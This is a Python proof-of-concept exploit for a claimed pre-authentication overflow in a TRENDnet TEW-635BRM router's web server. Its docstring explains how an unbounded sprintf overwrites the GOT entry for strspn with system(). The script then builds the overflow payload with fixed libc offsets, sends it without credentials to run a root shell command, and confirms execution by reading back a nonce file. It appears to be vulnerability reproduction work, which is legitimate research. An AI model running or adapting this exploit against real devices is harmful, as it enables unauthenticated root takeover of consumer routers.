#!/usr/bin/env python3
"""CVE-2026-151116 -- TRENDnet TEW-635BRM 1.00.1C mini_httpd request-line
`.htm` rewrite: unbounded sprintf into a fixed global buffer -> GOT overwrite
-> pre-authentication PC control / command execution (CWE-787).

Static root cause (mini_httpd, MIPS BE, base 0x400000, data/GOT at 0x10000000):

    path = request path (request line accepted up to 10000 bytes)
    if (strstr(path, ".cgi") == NULL && strstr(path, ".htm") != NULL) {
        if (*path == '/') path++;
        sprintf(0x100001f4, "/setup.cgi?next_file=%s", path);  // unbounded
        path = 0x100001f4;
    }

The global buffer at 0x100001f4 is followed by the GOT at 0x10001120.
The path is first lowercased by strlowr() (A-Z -> a-z; payload must stay
lowercase-safe).  Writing 4 bytes at payload index 3863 overwrites the GOT
slot of strspn (0x1000117c) -- the very next libc call on the rewritten
string.  Replacing it with system() (libc base + 0x2bae0) runs

    system("/setup.cgi?next_file=/x.htm;<cmd>;aaa...aaa.htm")

i.e. <cmd> is executed by /bin/sh as root, pre-authentication.

EVIDENCE CHANNEL
----------------
<cmd> is `/bin/echo <random nonce> >/usr/www/p151116_<nonce>.txt`, written
into the mini_httpd document root; the file is then read back with an
authenticated GET /p151116_<nonce>.txt and compared to the nonce.
Controls:
  * the proof path returns 404 before the exploit request;
  * a benign short `.htm` path (/index.htm) is served normally;
  * the exploit request is sent with NO Authorization header.
The mini_httpd worker forked for the exploit connection crashes after
system() returns (its GOT is corrupted); the listening parent survives, so
the read-back succeeds.  libc base 0x77f37000 is deterministic because the
image boots with kernel.randomize_va_space=0 (the device's Linux 2.6 kernel
has no ASLR either); override with --libc-base / --system-offset.
"""
import argparse
import base64
import http.client
import os
import re
import socket
import struct
import sys
import time

USER, PASS = "admin", "password"
OFF_STRSPN = 3863          # payload index -> GOT[strspn] (0x1000117c)
DEFAULT_LIBC_BASE = 0x77F37000
DEFAULT_SYSTEM_OFF = 0x2BAE0


def raw_request(host, port, path_bytes, timeout=10):
    """Send a raw HTTP/1.1 GET without any credentials; return raw response."""
    req = b"GET " + path_bytes + b" HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n"
    try:
        s = socket.create_connection((host, port), timeout=timeout)
        s.sendall(req)
        s.settimeout(timeout)
        data = b""
        try:
            while True:
                c = s.recv(8192)
                if not c:
                    break
                data += c
        except Exception:
            pass
        s.close()
        return data
    except Exception as e:
        return b"<request failed: %s>" % str(e).encode()


def get(host, port, path, retries=4, timeout=15):
    hdr = "Basic " + base64.b64encode(("%s:%s" % (USER, PASS)).encode()).decode()
    st, body = 0, b""
    for _ in range(retries):
        try:
            c = http.client.HTTPConnection(host, port, timeout=timeout)
            c.request("GET", path, headers={"Authorization": hdr})
            r = c.getresponse()
            body = r.read()
            st = r.status
            c.close()
        except Exception as e:
            st, body = 0, ("<request failed: %s>" % e).encode()
        if st in (200, 404):
            break
        time.sleep(1)
    return st, body


def build_payload(system_addr, cmd):
    """Return the request path (bytes) that hijacks GOT[strspn] -> system()."""
    buf = bytearray(b"a" * 3900)
    prefix = b"/x.htm;" + cmd.encode("ascii") + b";"
    buf[:len(prefix)] = prefix
    buf[OFF_STRSPN:OFF_STRSPN + 4] = struct.pack(">I", system_addr)
    return b"/" + bytes(buf) + b".htm"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="http://host:port")
    ap.add_argument("--libc-base", type=lambda x: int(x, 0), default=DEFAULT_LIBC_BASE)
    ap.add_argument("--system-offset", type=lambda x: int(x, 0), default=DEFAULT_SYSTEM_OFF)
    a = ap.parse_args()

    m = re.match(r"^http://([^/:]+):(\d+)$", a.target.rstrip("/"))
    if not m:
        print("bad --target, expected http://host:port")
        print("REPRO_VERDICT: FAIL bad --target")
        return 2
    host, port = m.group(1), int(m.group(2))

    nonce = os.urandom(8).hex()
    system_addr = (a.libc_base + a.system_offset) & 0xFFFFFFFF
    proof_name = "p151116_%s.txt" % nonce
    cmd = "/bin/echo %s >/usr/www/%s" % (nonce, proof_name)
    path = build_payload(system_addr, cmd)

    rows = []
    ok = True

    def check(kind, desc, observed, holds):
        nonlocal ok
        rows.append((kind, desc, str(observed)[:80], bool(holds)))
        if not holds:
            ok = False

    # -- setup: server alive (authenticated GET) -----------------------------
    st, body = get(host, port, "/index.htm")
    check("setup", "mini_httpd serving /index.htm", "HTTP %d, %d bytes" % (st, len(body)),
          st == 200 and len(body) > 300)

    # -- control: proof file absent before -----------------------------------
    st, _ = get(host, port, "/" + proof_name)
    check("control", "proof file absent before exploit", "HTTP %d" % st, st == 404)

    # -- control: benign short .htm path is served ---------------------------
    resp = raw_request(host, port, b"/index.htm")
    ok_ctl = resp.lower().startswith(b"http/1.") and (b" 401" in resp[:40] or b" 200" in resp[:40])
    check("control", "benign short .htm path answered normally (no auth -> 401, no crash)",
          resp[:30], ok_ctl)

    # -- exploit: pre-auth raw request, long .htm path, GOT[strspn]=system ---
    print("[*] libc base %#x + system offset %#x -> system() %#x"
          % (a.libc_base, a.system_offset, system_addr))
    print("[*] request path length %d, GOT[strspn] overwrite at payload index %d"
          % (len(path), OFF_STRSPN))
    resp = raw_request(host, port, path, timeout=12)
    check("exploit", "pre-auth raw GET with 3905-byte .htm path sent (no Authorization)",
          "response %r" % resp[:40], True)

    # the worker runs system() then crashes; the daemon forks per connection
    got = b""
    for _ in range(8):
        time.sleep(1)
        gs, got = get(host, port, "/" + proof_name)
        if gs == 200 and got.strip() == nonce.encode():
            break
    check("exploit", "injected command executed as root: random nonce read back over HTTP",
          "HTTP %d %r" % (gs, got[:40]), gs == 200 and got.strip() == nonce.encode())

    # -- after: listening daemon still serves other clients ------------------
    st, body = get(host, port, "/index.htm")
    check("after", "mini_httpd parent still serving after exploit",
          "HTTP %d, %d bytes" % (st, len(body)), st == 200)

    print("%-8s %-62s %-82s %s" % ("kind", "check", "observed", "holds?"))
    print("-" * 170)
    for kind, desc, observed, holds in rows:
        print("%-8s %-62s %-82s %s" % (kind, desc[:62], observed, "YES" if holds else "no"))
    print()
    if ok:
        print("REPRO_VERDICT: PASS pre-auth mini_httpd .htm rewrite overflow hijacked "
              "GOT[strspn]->system() and executed a command as root "
              "(nonce %s read back over HTTP from /%s)" % (nonce, proof_name))
        return 0
    print("REPRO_VERDICT: FAIL GOT hijack / command execution not confirmed (see checks above)")
    return 1


if __name__ == "__main__":
    sys.exit(main())
